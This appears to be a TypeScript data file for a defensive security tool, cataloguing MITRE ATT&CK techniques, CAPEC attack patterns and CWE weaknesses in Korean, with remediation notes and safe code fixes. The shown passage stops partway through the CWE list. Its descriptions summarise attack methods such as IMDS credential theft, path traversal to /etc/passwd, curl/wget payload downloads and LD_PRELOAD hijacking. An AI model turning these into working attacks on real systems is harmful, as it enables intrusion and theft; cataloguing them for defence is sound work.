// [P6] 서버리스(Vercel) ESM 해석 수정 — 이 파일은 server/app.ts → llmValidation.ts
// 체인으로 서버 번들에 포함된다. Vercel은 TS를 JS로 컴파일하면서 확장자를
// 재작성하지 않으므로, 서버 reachable 파일의 상대 import는 .ts 확장을 명시해야 한다.
// (확장자 없는 값 import는 프로덕션에서 ERR_MODULE_NOT_FOUND → API 전체 500 발생)
// 타입 전용 import는 `import type`으로 선언해 컴파일 시 확실히 제거된다.
import type {
  AnalyzedEvent,
  AttackTactic,
  AttackTechnique,
  CapecPattern,
  CveRecord,
  CweWeakness,
  DeviceCategory,
  KillChainIncident,
  LogCollectionBatch,
  LogCollectorConfig,
  LogSourceType,
  MonitoredAsset,
  ParsedStixSummary,
  SigmaRule,
  StixGraphEdge,
  StixGraphNode,
} from '../types/security.ts';
import { groupKillChainFlows } from '../lib/killChain.ts';

export const ATTACK_TACTICS: AttackTactic[] = [
  { id: 'TA0001', shortName: 'initial-access', name: 'Initial Access', nameKo: '초기 침투', order: 1 },
  { id: 'TA0002', shortName: 'execution', name: 'Execution', nameKo: '실행', order: 2 },
  { id: 'TA0003', shortName: 'persistence', name: 'Persistence', nameKo: '지속성', order: 3 },
  { id: 'TA0004', shortName: 'privilege-escalation', name: 'Privilege Escalation', nameKo: '권한 상승', order: 4 },
  // [F10] ATT&CK v20.2에서 TA0005가 'Defense Evasion'(defense-evasion)에서
  // 'Stealth'(stealth)로 개명되었다 — check:attack가 shortname 변경을 CI에서 차단한다.
  { id: 'TA0005', shortName: 'stealth', name: 'Stealth', nameKo: '스텔스 (구 방어 회피)', order: 5 },
  // [F10] ATT&CK v20.2에 신설된 전술 — T1562(Impair Defenses) 폐기에 따른 후속 전술.
  { id: 'TA0112', shortName: 'defense-impairment', name: 'Defense Impairment', nameKo: '방어 무력화', order: 6 },
  { id: 'TA0006', shortName: 'credential-access', name: 'Credential Access', nameKo: '자격 증명 접근', order: 7 },
  { id: 'TA0007', shortName: 'discovery', name: 'Discovery', nameKo: '탐색', order: 8 },
  { id: 'TA0008', shortName: 'lateral-movement', name: 'Lateral Movement', nameKo: '측면 이동', order: 9 },
  { id: 'TA0009', shortName: 'collection', name: 'Collection', nameKo: '수집', order: 10 },
  { id: 'TA0011', shortName: 'command-and-control', name: 'Command & Control', nameKo: '명령 및 제어', order: 11 },
  { id: 'TA0010', shortName: 'exfiltration', name: 'Exfiltration', nameKo: '유출', order: 12 },
  { id: 'TA0040', shortName: 'impact', name: 'Impact', nameKo: '영향', order: 13 },
];

export const ATTACK_TECHNIQUES: AttackTechnique[] = [
  // Initial Access
  {
    id: 'T1190',
    tacticId: 'TA0001',
    name: 'Exploit Public-Facing Application',
    nameKo: '외부 공개 애플리케이션 취약점 악용',
    descriptionKo: '인터넷에 노출된 웹 API, 리버스 프록시, 게이트웨이의 입력 검증 또는 역직렬화 결함을 악용하여 초기 거점을 확보합니다.',
    platforms: ['Containers', 'Linux', 'Windows', 'SaaS'],
    mappingStatus: 'official',
    capecIds: ['CAPEC-66', 'CAPEC-63', 'CAPEC-664', 'CAPEC-248'],
  },
  {
    id: 'T1566',
    tacticId: 'TA0001',
    name: 'Phishing',
    nameKo: '피싱을 통한 초기 침투',
    descriptionKo: '사회공학적 기법으로 악성 링크나 OAuth 동의 화면을 유도하여 사용자 자격 증명이나 세션을 탈취합니다.',
    platforms: ['SaaS', 'Office 365', 'Google Workspace'],
    mappingStatus: 'llm-inferred',
    mappingNoteKo: '사회공학적 기법으로 공식 1:1 매핑이 부분적이나 의미 유사도 분석을 통해 CAPEC-163/151과 연결됨',
    capecIds: ['CAPEC-163', 'CAPEC-151'],
    inferredConfidence: 93,
  },
  {
    id: 'T1195',
    tacticId: 'TA0001',
    name: 'Supply Chain Compromise',
    nameKo: '소프트웨어 공급망 침해',
    descriptionKo: 'CI/CD 파이프라인, npm/PyPI 패키지, 컨테이너 베이스 이미지를 변조하여 배포 전 악성 코드를 삽입합니다.',
    platforms: ['Linux', 'Containers', 'CI/CD'],
    mappingStatus: 'official',
    capecIds: ['CAPEC-438', 'CAPEC-477'],
  },
  // Execution
  {
    id: 'T1059',
    tacticId: 'TA0002',
    name: 'Command & Scripting Interpreter',
    nameKo: '명령어 및 스크립트 인터프리터 실행',
    descriptionKo: 'Bash, PowerShell, Python 등 인터프리터에 악의적 명령을 주입해 임의 OS 명령을 실행합니다.',
    platforms: ['Linux', 'Windows', 'Containers'],
    mappingStatus: 'official',
    capecIds: ['CAPEC-88', 'CAPEC-242'],
  },
  {
    id: 'T1609',
    tacticId: 'TA0002',
    name: 'Container Administration Command',
    nameKo: '컨테이너 관리 명령 실행',
    descriptionKo: 'Kubernetes exec 또는 Docker API를 악용하여 실행 중인 컨테이너 내부에서 원격 명령을 수행합니다.',
    platforms: ['Containers', 'Kubernetes'],
    mappingStatus: 'llm-inferred',
    mappingNoteKo: '클라우드 네이티브 실행 기법으로 CAPEC-122(권한 남용) 및 CAPEC-88과 유사도 추론 매핑',
    capecIds: ['CAPEC-122', 'CAPEC-88'],
    inferredConfidence: 89,
  },
  {
    id: 'T1203',
    tacticId: 'TA0002',
    name: 'Exploitation for Client Execution',
    nameKo: '클라이언트 실행 취약점 악용',
    descriptionKo: '파서·역직렬화 엔진이나 런타임 메모리 결함을 악용해 코드를 실행합니다.',
    platforms: ['Linux', 'Windows', 'macOS'],
    mappingStatus: 'official',
    capecIds: ['CAPEC-248', 'CAPEC-242'],
  },
  // Persistence
  {
    id: 'T1505',
    tacticId: 'TA0003',
    name: 'Server Software Component',
    nameKo: '서버 소프트웨어 컴포넌트 악용 (웹셸)',
    descriptionKo: '웹 서버에 웹셸이나 악성 필터 모듈을 업로드하여 지속적인 원격 접근 통로를 유지합니다.',
    platforms: ['Linux', 'Windows', 'Web'],
    mappingStatus: 'official',
    capecIds: ['CAPEC-650', 'CAPEC-126'],
  },
  {
    id: 'T1053',
    tacticId: 'TA0003',
    name: 'Scheduled Task/Job',
    nameKo: '예약 작업 및 CronJob 등록',
    descriptionKo: 'systemd timer, crontab, Kubernetes CronJob을 이용해 재부팅 이후에도 악성 페이로드가 재실행되도록 합니다.',
    platforms: ['Linux', 'Windows', 'Containers'],
    mappingStatus: 'official',
    capecIds: ['CAPEC-504'],
  },
  {
    id: 'T1098',
    tacticId: 'TA0003',
    name: 'Account Manipulation',
    nameKo: '계정 및 IAM 정책 조작',
    descriptionKo: '클라우드 IAM 역할에 추가 권한을 부여하거나 SSH 공개키·Access Key를 은밀히 등록합니다.',
    platforms: ['AWS', 'GCP', 'Azure AD', 'Linux'],
    mappingStatus: 'unmapped',
    mappingNoteKo: 'MITRE 공식 CAPEC 매핑 테이블 공백 항목 — LLM 유사도 추론으로 보완 가능',
    capecIds: [],
  },
  // Privilege Escalation
  {
    id: 'T1611',
    tacticId: 'TA0004',
    name: 'Escape to Host',
    nameKo: '컨테이너 호스트 탈출',
    descriptionKo: 'Privileged 컨테이너 설정이나 runc/커널 취약점을 악용해 컨테이너 격리를 벗어나 호스트 루트 권한을 획득합니다.',
    platforms: ['Containers', 'Linux'],
    mappingStatus: 'official',
    capecIds: ['CAPEC-233', 'CAPEC-122'],
  },
  {
    id: 'T1068',
    tacticId: 'TA0004',
    name: 'Exploitation for Privilege Escalation',
    nameKo: '권한 상승 취약점 악용',
    descriptionKo: '로컬 서비스나 커널, SUID 바이너리 결함을 이용해 관리자/root 권한을 탈취합니다.',
    platforms: ['Linux', 'Windows'],
    mappingStatus: 'official',
    capecIds: ['CAPEC-233', 'CAPEC-122'],
  },
  {
    id: 'T1548',
    tacticId: 'TA0004',
    name: 'Abuse Elevation Control Mechanism',
    nameKo: '권한 상승 제어 메커니즘 남용',
    descriptionKo: 'sudoers 설정 오류나 UAC 우회, 과도한 RBAC 바인딩을 악용합니다.',
    platforms: ['Linux', 'Windows', 'macOS'],
    mappingStatus: 'official',
    capecIds: ['CAPEC-122', 'CAPEC-13'],
  },
  // Defense Evasion
  {
    id: 'T1078',
    tacticId: 'TA0005',
    name: 'Valid Accounts',
    nameKo: '유효 계정 도용 및 위장',
    descriptionKo: '탈취한 정상 서비스 계정이나 API 토큰을 사용하여 탐지 룰을 우회하고 정상 트래픽으로 위장합니다.',
    platforms: ['Cloud', 'SaaS', 'Linux', 'Windows'],
    mappingStatus: 'llm-inferred',
    mappingNoteKo: '정상 행위 위장 기법으로 CAPEC-115(인증 우회) 및 CAPEC-151(신원 위장)과 추론 매핑',
    capecIds: ['CAPEC-115', 'CAPEC-151'],
    inferredConfidence: 91,
  },
  {
    id: 'T1574',
    tacticId: 'TA0005',
    name: 'Hijack Execution Flow',
    nameKo: '실행 흐름 하이재킹 (환경변수/라이브러리)',
    descriptionKo: 'LD_PRELOAD, PATH 조작, 동적 라이브러리 하이재킹으로 정상 바이너리 실행 시 악성 코드를 로드합니다.',
    platforms: ['Linux', 'Windows', 'macOS'],
    mappingStatus: 'official',
    capecIds: ['CAPEC-13'],
  },
  {
    // [F10] T1562(Impair Defenses)는 ATT&CK v20.2에서 공식 취소(revoked)되어
    // 후속 기법 T1685(Disable or Modify Tools)·신설 전술 TA0112(defense-impairment)로
    // 대체되었다. check:attack 스크립트가 이 정합성을 CI에서 강제한다.
    id: 'T1685',
    tacticId: 'TA0112',
    name: 'Disable or Modify Tools',
    nameKo: '보안 도구 비활성화 또는 변조',
    descriptionKo:
      'EDR·IDS·안티바이러스·로그 수집 에이전트 등 보안 도구를 비활성화하거나 변조하여 탐지 및 방어 기능을 무력화합니다.',
    platforms: ['Linux', 'Windows', 'macOS', 'Containers', 'ESXi', 'IaaS', 'Network Devices'],
    mappingStatus: 'unmapped',
    mappingNoteKo:
      'T1562 폐기(v20.2)로 이관된 방어 무력화 영역 — CAPEC 매핑 공백, LLM 추론 보완 대상',
    capecIds: [],
  },
  // Credential Access
  {
    id: 'T1552',
    tacticId: 'TA0006',
    name: 'Unsecured Credentials',
    nameKo: '비보안 자격 증명 탈취 (IMDS/환경변수)',
    descriptionKo: '클라우드 메타데이터(169.254.169.254), .env 파일, Kubernetes Secret에서 평문 키를 수집합니다.',
    platforms: ['AWS', 'GCP', 'Containers', 'Linux'],
    mappingStatus: 'official',
    capecIds: ['CAPEC-410', 'CAPEC-664'],
  },
  {
    id: 'T1528',
    tacticId: 'TA0006',
    name: 'Steal Application Access Token',
    nameKo: '애플리케이션 액세스 토큰(JWT/OAuth) 탈취',
    descriptionKo: '서명 검증 결함 또는 XSS를 통해 JWT/OAuth 액세스 토큰을 탈취하거나 위조합니다.',
    platforms: ['SaaS', 'Web', 'Cloud'],
    mappingStatus: 'official',
    capecIds: ['CAPEC-196', 'CAPEC-63'],
  },
  {
    id: 'T1110',
    tacticId: 'TA0006',
    name: 'Brute Force',
    nameKo: '무차별 대입 및 크리덴셜 스터핑',
    descriptionKo: 'API 로그인 엔드포인트나 SSH에 대량 인증 시도를 수행하여 약한 비밀번호를 탈취합니다.',
    platforms: ['SaaS', 'Linux', 'Windows'],
    mappingStatus: 'official',
    capecIds: ['CAPEC-49'],
  },
  // Discovery
  {
    id: 'T1083',
    tacticId: 'TA0007',
    name: 'File & Directory Discovery',
    nameKo: '파일 및 디렉터리 구조 탐색',
    descriptionKo: '경로 탐색(Path Traversal)이나 셸 명령으로 민감 설정 파일(/etc/passwd, kubeconfig)을 열거합니다.',
    platforms: ['Linux', 'Windows', 'Web'],
    mappingStatus: 'official',
    capecIds: ['CAPEC-126'],
  },
  {
    id: 'T1580',
    tacticId: 'TA0007',
    name: 'Cloud Infrastructure Discovery',
    nameKo: '클라우드 인프라 및 리소스 열거',
    descriptionKo: '탈취한 IAM 자격 증명으로 S3 버킷, RDS 인스턴스, VPC 구성을 조회합니다.',
    platforms: ['AWS', 'GCP', 'Azure'],
    mappingStatus: 'official',
    capecIds: ['CAPEC-410'],
  },
  // Lateral Movement
  {
    id: 'T1021',
    tacticId: 'TA0008',
    name: 'Remote Services',
    nameKo: '원격 서비스 악용 측면 이동',
    descriptionKo: '탈취한 자격 증명이나 내부 서비스 메시를 통해 SSH, RDP, 내부 DB 포트로 이동합니다.',
    platforms: ['Linux', 'Windows', 'Cloud'],
    mappingStatus: 'official',
    capecIds: ['CAPEC-555', 'CAPEC-115'],
  },
  {
    id: 'T1550',
    tacticId: 'TA0008',
    name: 'Use Alternate Authentication Material',
    nameKo: '대체 인증 수단(세션/JWT) 재사용',
    descriptionKo: '비밀번호 없이 탈취한 세션 쿠키나 서명 위조 토큰으로 마이크로서비스 간 인증을 통과합니다.',
    platforms: ['Cloud', 'SaaS', 'Web'],
    mappingStatus: 'official',
    capecIds: ['CAPEC-196', 'CAPEC-94'],
  },
  // Collection
  {
    id: 'T1530',
    tacticId: 'TA0009',
    name: 'Data from Cloud Storage',
    nameKo: '클라우드 스토리지 데이터 수집',
    descriptionKo: '과도한 권한이 부여된 오브젝트 스토리지(S3/GCS) 또는 백업 스냅샷에서 고객 데이터를 대량 조회합니다.',
    platforms: ['AWS', 'GCP', 'Azure'],
    mappingStatus: 'official',
    capecIds: ['CAPEC-410', 'CAPEC-122'],
  },
  {
    id: 'T1213',
    tacticId: 'TA0009',
    name: 'Data from Information Repositories',
    nameKo: '내부 데이터베이스 및 저장소 데이터 수집',
    descriptionKo: 'SQL 인젝션 또는 탈취한 DB 커넥션을 통해 핵심 비즈니스 테이블을 덤프합니다.',
    platforms: ['SaaS', 'Database', 'Web'],
    mappingStatus: 'official',
    capecIds: ['CAPEC-66'],
  },
  // Command & Control
  {
    id: 'T1071',
    tacticId: 'TA0011',
    name: 'Application Layer Protocol',
    nameKo: '애플리케이션 계층(HTTPS/DNS) C2 통신',
    descriptionKo: '정상 HTTPS API 트래픽이나 DNS 쿼리에 명령 채널을 은닉하여 외부 C2 서버와 통신합니다.',
    platforms: ['Linux', 'Windows', 'Containers'],
    mappingStatus: 'official',
    capecIds: ['CAPEC-216'],
  },
  {
    id: 'T1105',
    tacticId: 'TA0011',
    name: 'Ingress Tool Transfer',
    nameKo: '외부 공격 도구 및 페이로드 다운로드',
    descriptionKo: '침해된 컨테이너나 서버에서 curl/wget으로 원격 바이너리 및 스캐너를 내려받습니다.',
    platforms: ['Linux', 'Containers'],
    mappingStatus: 'llm-inferred',
    mappingNoteKo: '외부 도구 전송 패턴으로 CAPEC-542(표적 악성코드 주입) 및 CAPEC-216과 연결됨',
    capecIds: ['CAPEC-542', 'CAPEC-216'],
    inferredConfidence: 86,
  },
  // Exfiltration
  {
    id: 'T1567',
    tacticId: 'TA0010',
    name: 'Exfiltration Over Web Service',
    nameKo: '외부 웹 서비스 기반 데이터 유출',
    descriptionKo: '수집한 DB 덤프나 시크릿을 외부 클라우드 스토리지, Webhook, 객체 저장소로 전송합니다.',
    platforms: ['Linux', 'Cloud', 'SaaS'],
    mappingStatus: 'official',
    capecIds: ['CAPEC-216'],
  },
  // Impact
  {
    id: 'T1486',
    tacticId: 'TA0040',
    name: 'Data Encrypted for Impact',
    nameKo: '데이터 암호화 및 랜섬웨어 마비',
    descriptionKo: '운영 데이터베이스나 스토리지 볼륨을 암호화하거나 키를 삭제하여 서비스 가용성을 파괴합니다.',
    platforms: ['Linux', 'Windows', 'Cloud'],
    mappingStatus: 'llm-inferred',
    mappingNoteKo: '가용성 파괴 행위로 CAPEC-542(표적 악성코드) 및 CAPEC-122와 추론 연결',
    capecIds: ['CAPEC-542', 'CAPEC-122'],
    inferredConfidence: 88,
  },
  {
    id: 'T1496',
    tacticId: 'TA0040',
    name: 'Resource Hijacking',
    nameKo: '클라우드 컴퓨팅 리소스 하이재킹',
    descriptionKo: '침해된 Kubernetes 노드에서 무단 암호화폐 채굴이나 대량 스팸 발송을 수행합니다.',
    platforms: ['Containers', 'Cloud', 'Linux'],
    mappingStatus: 'official',
    capecIds: ['CAPEC-122'],
  },
];

export const CAPEC_PATTERNS: CapecPattern[] = [
  {
    id: 'CAPEC-66',
    name: 'SQL Injection',
    nameKo: 'SQL 인젝션 공격 패턴',
    likelihood: 'High',
    severity: 'Very High',
    descriptionKo: '사용자 입력값이 검증 없이 SQL 쿼리 구문과 결합되어 데이터베이스 임의 조회, 변조, 인증 우회를 유발합니다.',
    prerequisitesKo: '파라미터 바인딩 미적용 동적 SQL 쿼리 및 외부 입력 노출',
    cweIds: ['CWE-89'],
    attackIds: ['T1190', 'T1213'],
  },
  {
    id: 'CAPEC-63',
    name: 'Cross-Site Scripting (XSS)',
    nameKo: '크로스 사이트 스크립팅 (XSS)',
    likelihood: 'High',
    severity: 'High',
    descriptionKo: '웹 응답에 악성 스크립트를 삽입하여 피해자 브라우저에서 세션 토큰 탈취 및 권한 대행을 수행합니다.',
    prerequisitesKo: '출력 인코딩 부재 및 미검증 DOM/HTML 렌더링',
    cweIds: ['CWE-79'],
    attackIds: ['T1190', 'T1528'],
  },
  {
    id: 'CAPEC-88',
    name: 'OS Command Injection',
    nameKo: 'OS 명령어 삽입 공격',
    likelihood: 'High',
    severity: 'Very High',
    descriptionKo: '애플리케이션이 셸 인터프리터로 전달하는 인자를 조작하여 호스트/컨테이너 내 임의 OS 명령을 실행합니다.',
    prerequisitesKo: 'exec/system 호출 시 셸 메타문자 필터링 미비',
    cweIds: ['CWE-78'],
    attackIds: ['T1059', 'T1609'],
  },
  {
    id: 'CAPEC-242',
    name: 'Code Injection',
    nameKo: '동적 코드/템플릿 인젝션',
    likelihood: 'Medium',
    severity: 'Very High',
    descriptionKo: 'eval, SSTI, 표현식 언어(SpEL/OGNL) 등에 악성 코드를 주입하여 서버 프로세스 컨텍스트에서 실행합니다.',
    prerequisitesKo: '신뢰할 수 없는 문자열의 동적 코드 평가',
    cweIds: ['CWE-94'],
    attackIds: ['T1059', 'T1203'],
  },
  {
    id: 'CAPEC-664',
    name: 'Server Side Request Forgery (SSRF)',
    nameKo: '서버 측 요청 위조 (SSRF)',
    likelihood: 'High',
    severity: 'High',
    descriptionKo: '서버의 외부 URL 요청 기능을 악용해 내부망 서비스나 클라우드 메타데이터(IMDS)에 무단 접근합니다.',
    prerequisitesKo: '사용자 제어 URL에 대한 도메인/IP 대역 검증 부재',
    cweIds: ['CWE-918'],
    attackIds: ['T1190', 'T1552'],
  },
  {
    id: 'CAPEC-126',
    name: 'Path Traversal',
    nameKo: '경로 탐색 (Path Traversal)',
    likelihood: 'High',
    severity: 'High',
    descriptionKo: '../ 시퀀스 등을 이용해 허용된 웹 루트 외부의 시스템 설정 파일과 시크릿을 열람하거나 덮어씁니다.',
    prerequisitesKo: '파일 경로 정규화 및 화이트리스트 검증 미흡',
    cweIds: ['CWE-22'],
    attackIds: ['T1083', 'T1505'],
  },
  {
    id: 'CAPEC-115',
    name: 'Authentication Bypass',
    nameKo: '인증 메커니즘 우회',
    likelihood: 'Medium',
    severity: 'Very High',
    descriptionKo: '인증 플로우의 논리적 결함이나 헤더 스푸핑을 통해 정상 자격 증명 없이 보호된 리소스에 접근합니다.',
    prerequisitesKo: '인증 미들웨어 누락 또는 신뢰할 수 없는 HTTP 헤더 기반 인가',
    cweIds: ['CWE-287', 'CWE-306'],
    attackIds: ['T1078', 'T1021'],
  },
  {
    id: 'CAPEC-196',
    name: 'Session Credential Falsification through Forging',
    nameKo: '세션/JWT 토큰 위조',
    likelihood: 'Medium',
    severity: 'Very High',
    descriptionKo: '약한 서명 키, alg:none 허용, 공개키 혼동 공격으로 JWT 또는 세션 쿠키를 임의 생성합니다.',
    prerequisitesKo: '암호화 서명 검증 오류 또는 예측 가능한 비밀키',
    cweIds: ['CWE-347', 'CWE-287'],
    attackIds: ['T1528', 'T1550'],
  },
  {
    id: 'CAPEC-233',
    name: 'Privilege Escalation',
    nameKo: '권한 경계 돌파 및 상승',
    likelihood: 'Medium',
    severity: 'Very High',
    descriptionKo: '컨테이너 런타임 결함, 과도한 Linux Capability, 커널 취약점을 통해 호스트 루트 권한을 탈취합니다.',
    prerequisitesKo: '최소 권한 원칙 위배(privileged 모드, root UID 실행)',
    cweIds: ['CWE-250', 'CWE-269'],
    attackIds: ['T1611', 'T1068'],
  },
  {
    id: 'CAPEC-122',
    name: 'Privilege Abuse',
    nameKo: '과도한 권한 및 RBAC 남용',
    likelihood: 'High',
    severity: 'High',
    descriptionKo: '서비스 계정이나 IAM 역할에 부여된 와일드카드(*) 권한을 악용하여 비인가 리소스를 제어합니다.',
    prerequisitesKo: '과도한 IAM/RBAC 권한 할당 및 직무 분리 부재',
    cweIds: ['CWE-269', 'CWE-732'],
    attackIds: ['T1609', 'T1611', 'T1548', 'T1530', 'T1496'],
  },
  {
    id: 'CAPEC-410',
    name: 'Information Elicitation',
    nameKo: '인프라 및 시크릿 정보 추출',
    likelihood: 'High',
    severity: 'High',
    descriptionKo: '클라우드 메타데이터, 오류 스택 트레이스, 공개 스토리지 API를 통해 내부 구조와 자격 증명을 탈취합니다.',
    prerequisitesKo: 'IMDSv1 허용, 민감 정보 노출 및 디버그 응답',
    cweIds: ['CWE-200', 'CWE-798'],
    attackIds: ['T1552', 'T1580', 'T1530'],
  },
  {
    id: 'CAPEC-248',
    name: 'Command Execution via Deserialization',
    nameKo: '안전하지 않은 역직렬화 악용',
    likelihood: 'Medium',
    severity: 'Very High',
    descriptionKo: '신뢰할 수 없는 직렬화 객체(Java/YAML/Pickle)를 복원할 때 가젯 체인을 실행하여 원격 명령을 수행합니다.',
    prerequisitesKo: '타입 화이트리스트 없는 역직렬화 허용',
    cweIds: ['CWE-502'],
    attackIds: ['T1190', 'T1203'],
  },
  {
    id: 'CAPEC-49',
    name: 'Password Brute Forcing',
    nameKo: '비밀번호 무차별 대입 공격',
    likelihood: 'High',
    severity: 'Medium',
    descriptionKo: '속도 제한 없는 인증 API에 자동화 사전 대입을 반복하여 사용자 계정을 탈취합니다.',
    prerequisitesKo: 'Rate Limiting 및 계정 잠금 정책 부재',
    cweIds: ['CWE-307'],
    attackIds: ['T1110'],
  },
  {
    id: 'CAPEC-438',
    name: 'Modification During Manufacture',
    nameKo: '빌드/공급망 아티팩트 변조',
    likelihood: 'Low',
    severity: 'Very High',
    descriptionKo: '오픈소스 종속성이나 CI/CD 빌드 파이프라인 단계에 백도어를 삽입하여 정상 배포물처럼 유포합니다.',
    prerequisitesKo: '무결성 검증(SBOM/서명) 없는 외부 아티팩트 사용',
    cweIds: ['CWE-494'],
    attackIds: ['T1195'],
  },
  {
    id: 'CAPEC-477',
    name: 'Signature Spoofing by Mixing Signed & Unsigned Content',
    nameKo: '서명 검증 우회 및 아티팩트 위변조',
    likelihood: 'Medium',
    severity: 'High',
    descriptionKo: '컨테이너 이미지 또는 패키지 매니페스트의 서명 검증 공백을 이용해 변조된 레이어를 주입합니다.',
    prerequisitesKo: 'Cosign/Sigstore 서명 정책 미적용',
    cweIds: ['CWE-494', 'CWE-347'],
    attackIds: ['T1195'],
  },
  {
    id: 'CAPEC-650',
    name: 'Upload a Web Shell to a Web Server',
    nameKo: '웹 서버 악성 웹셸 업로드',
    likelihood: 'Medium',
    severity: 'Very High',
    descriptionKo: '파일 업로드 검증 우회로 실행 가능한 스크립트(.jsp/.php/.py)를 업로드하여 영구 백도어를 구축합니다.',
    prerequisitesKo: '파일 확장자/MIME 검증 및 실행 격리 부재',
    cweIds: ['CWE-434'],
    attackIds: ['T1505'],
  },
  {
    id: 'CAPEC-555',
    name: 'Remote Services with Stolen Credentials',
    nameKo: '탈취 자격 증명 기반 원격 서비스 접근',
    likelihood: 'High',
    severity: 'High',
    descriptionKo: '내부망 DB, SSH, 관리 콘솔에 탈취된 키로 로그인하여 측면 이동을 수행합니다.',
    prerequisitesKo: '내부망 세그멘테이션 및 MFA 미적용',
    cweIds: ['CWE-287', 'CWE-798'],
    attackIds: ['T1021'],
  },
  {
    id: 'CAPEC-216',
    name: 'Communication Channel Manipulation',
    nameKo: '통신 채널 은닉 및 C2 터널링',
    likelihood: 'Medium',
    severity: 'High',
    descriptionKo: '허용된 아웃바운드 HTTPS/DNS 프로토콜에 암호화된 명령 및 유출 데이터를 은닉합니다.',
    prerequisitesKo: 'Egress 네트워크 정책 및 DNS 검사 부재',
    cweIds: ['CWE-200'],
    attackIds: ['T1071', 'T1105', 'T1567'],
  },
  {
    id: 'CAPEC-163',
    name: 'Spear Phishing',
    nameKo: '표적형 스피어 피싱',
    likelihood: 'High',
    severity: 'High',
    descriptionKo: '개발자·운영자를 표적으로 정교한 인증 페이지나 악성 PR/이슈 링크를 전달합니다.',
    prerequisitesKo: '피싱 방지 MFA(FIDO2) 미적용',
    cweIds: ['CWE-287'],
    attackIds: ['T1566'],
  },
  {
    id: 'CAPEC-151',
    name: 'Identity Spoofing',
    nameKo: '신원 및 발신자 위장',
    likelihood: 'Medium',
    severity: 'High',
    descriptionKo: '신뢰할 수 있는 내부 시스템, 관리자, OAuth 클라이언트로 신원을 위장하여 접근을 획득합니다.',
    prerequisitesKo: '상호 TLS(mTLS) 또는 엄격한 IdP 검증 부재',
    cweIds: ['CWE-287'],
    attackIds: ['T1566', 'T1078'],
  },
  {
    id: 'CAPEC-504',
    name: 'Task Impersonation',
    nameKo: '예약 작업 위장 및 지속성 확보',
    likelihood: 'Medium',
    severity: 'High',
    descriptionKo: '시스템 스케줄러나 K8s 워크로드 스펙을 변조해 정상 배치 작업처럼 위장 실행합니다.',
    prerequisitesKo: '워크로드 무결성 감사 및 Admission Control 부재',
    cweIds: ['CWE-732'],
    attackIds: ['T1053'],
  },
  {
    id: 'CAPEC-13',
    name: 'Subverting Environment Variable Values',
    nameKo: '환경 변수 변조 실행 흐름 탈취',
    likelihood: 'Medium',
    severity: 'High',
    descriptionKo: 'LD_PRELOAD, NODE_OPTIONS, CLASSPATH 등 환경 변수를 오염시켜 임의 라이브러리를 로드합니다.',
    prerequisitesKo: '실행 전 환경 변수 정화 미수행',
    cweIds: ['CWE-732'],
    attackIds: ['T1574', 'T1548'],
  },
  {
    id: 'CAPEC-94',
    name: 'Adversary in the Middle (AiTM)',
    nameKo: '중간자 공격 기반 세션 가로채기',
    likelihood: 'Low',
    severity: 'High',
    descriptionKo: '암호화 검증이 누락된 내부 통신 구간에서 토큰이나 인증 세션을 가로챕니다.',
    prerequisitesKo: 'mTLS 미적용 또는 TLS 인증서 검증 비활성화',
    cweIds: ['CWE-287'],
    attackIds: ['T1550'],
  },
  {
    id: 'CAPEC-542',
    name: 'Targeted Malware',
    nameKo: '표적 페이로드 및 악성 바이너리 실행',
    likelihood: 'Medium',
    severity: 'Very High',
    descriptionKo: '특정 서버 환경에 맞춘 랜섬웨어·백도어 바이너리를 반입하여 서비스 데이터를 파괴하거나 장악합니다.',
    prerequisitesKo: '런타임 파일 무결성(FIM) 및 Egress 차단 부재',
    cweIds: ['CWE-494', 'CWE-250'],
    attackIds: ['T1105', 'T1486'],
  },
];

export const CWE_WEAKNESSES: CweWeakness[] = [
  {
    id: 'CWE-89',
    name: 'Improper Neutralization of Special Elements used in an SQL Command',
    nameKo: 'SQL 명령 특수 요소 미검증 (SQL Injection)',
    category: 'Injection',
    descriptionKo: '동적 문자열 결합으로 SQL을 생성할 때 공격자가 쿼리 구조를 조작할 수 있는 약점입니다.',
    remediationKo: '모든 데이터베이스 질의에 Prepared Statement / ORM 파라미터 바인딩을 강제하고 최소 DB 권한을 부여합니다.',
    devsecopsGate: 'SAST (Semgrep sql-injection rule) + PR 자동 차단',
    codeExampleFix: 'db.query("SELECT id, email FROM users WHERE id = $1", [userId]);',
    cveIds: ['CVE-2023-34362'],
  },
  {
    id: 'CWE-78',
    name: 'Improper Neutralization of Special Elements used in an OS Command',
    nameKo: 'OS 명령어 삽입 약점',
    category: 'Injection',
    descriptionKo: '외부 입력값을 셸 명령 문자열에 직접 연결하여 임의 명령이 실행됩니다.',
    remediationKo: 'execFile/spawn 등 셸을 거치지 않는 인자 배열 API를 사용하고 입력값을 엄격한 화이트리스트로 검증합니다.',
    devsecopsGate: 'SAST (child_process.exec 금지 룰) + DAST Fuzzing',
    codeExampleFix: 'execFile("/usr/bin/convert", [safeInputPath, safeOutputPath], { shell: false });',
    cveIds: ['CVE-2024-6387'],
  },
  {
    id: 'CWE-918',
    name: 'Server-Side Request Forgery (SSRF)',
    nameKo: '서버 측 요청 위조 약점',
    category: 'Network / Access',
    descriptionKo: '서버가 사용자 지정 URL을 검증 없이 호출하여 사설망 IP나 169.254.169.254 메타데이터에 접근합니다.',
    remediationKo: '허용 도메인 Allowlist를 적용하고 사설 IP/링크로컬 대역(169.254.0.0/16)을 차단하며 IMDSv2를 강제합니다.',
    devsecopsGate: 'IaC Policy (AWS IMDSv2 HttpTokens=required) + SSRF SAST',
    codeExampleFix: 'if (isPrivateOrLinkLocalIp(resolvedIp)) throw new Error("Blocked SSRF target");',
    cveIds: ['CVE-2021-26855'],
  },
  {
    id: 'CWE-79',
    name: 'Cross-site Scripting (XSS)',
    nameKo: '크로스 사이트 스크립팅 약점',
    category: 'Injection',
    descriptionKo: '검증되지 않은 사용자 입력을 HTML/JS 컨텍스트에 그대로 출력하여 스크립트가 실행됩니다.',
    remediationKo: '컨텍스트 기반 자동 이스케이프(React JSX)를 유지하고 dangerouslySetInnerHTML 사용 시 DOMPurify 및 엄격한 CSP를 적용합니다.',
    devsecopsGate: 'ESLint security plugin + CSP Header 검증',
    codeExampleFix: 'const cleanHtml = DOMPurify.sanitize(rawContent, { ALLOWED_TAGS: ["b", "p"] });',
    cveIds: ['CVE-2023-4966'],
  },
  {
    id: 'CWE-287',
    name: 'Improper Authentication',
    nameKo: '부적절한 인증 처리',
    category: 'Authentication',
    descriptionKo: '사용자 신원 또는 서비스 간 토큰 검증이 불완전하여 우회가 발생합니다.',
    remediationKo: '중앙 IdP(OIDC)와 피싱 방지 MFA를 적용하고 내부 서비스 간 통신에는 mTLS를 강제합니다.',
